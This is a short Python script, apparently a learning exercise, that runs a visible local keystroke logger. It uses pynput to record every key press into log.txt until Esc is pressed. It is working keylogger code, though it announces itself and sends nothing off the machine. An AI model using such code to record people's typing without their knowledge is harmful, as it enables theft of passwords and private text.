import sys

try:
    # Import pynput library to monitor keyboard input events
    from pynput.keyboard import Key, Listener
except ImportError:
    print("[-] Error: 'pynput' library is not installed on your system.")
    print("[*] To install it, run this command in your Terminal: pip install pynput")
    sys.exit(1)

# Define the log file path
log_file_path = "log.txt"

def write_to_file(key):
    """
    Callback function triggered on every key press.
    Cleans up the key formatting and appends it to the log file.
    """
    key_data = str(key)
    
    # Remove single quotes around characters for cleaner logs
    key_data = key_data.replace("'", "")
    
    # Handle and normalize special keys
    if key_data == "Key.space":
        key_data = " " # Write actual space instead of 'Key.space'
    elif key_data == "Key.enter":
        key_data = "\n[ENTER]\n" # Newline on Enter key
    elif key_data == "Key.backspace":
        key_data = " [BACKSPACE] "
    elif key_data == "Key.tab":
        key_data = " [TAB] "
    elif "Key" in key_data:
        # Capture other special keys like Ctrl, Alt, Shift, etc.
        key_data = f" [{key_data.split('.')[1].upper()}] "

    # Append the key data to the log file
    with open(log_file_path, "a", encoding="utf-8") as f:
        f.write(key_data)

def on_release(key):
    """
    Callback function triggered when a key is released.
    Stops the listener safely when the 'Esc' key is pressed.
    """
    if key == Key.esc:
        print("\n[-] Monitoring stopped. Log file saved successfully.")
        return False # Returning False stops the Listener thread

# Display welcome message and instructions to the user
print("=" * 50)
print("⚡ Project 02: System-Hook (Local Keystroke Logger)")
print("[*] The logger is active and recording keystrokes...")
print(f"[*] Results will be automatically saved to: {log_file_path}")
print("[*] To stop the logger safely, press the [ ESC ] key.")
print("=" * 50)

# Start listening to keyboard events in the background
with Listener(on_press=write_to_file, on_release=on_release) as listener:
    listener.join()
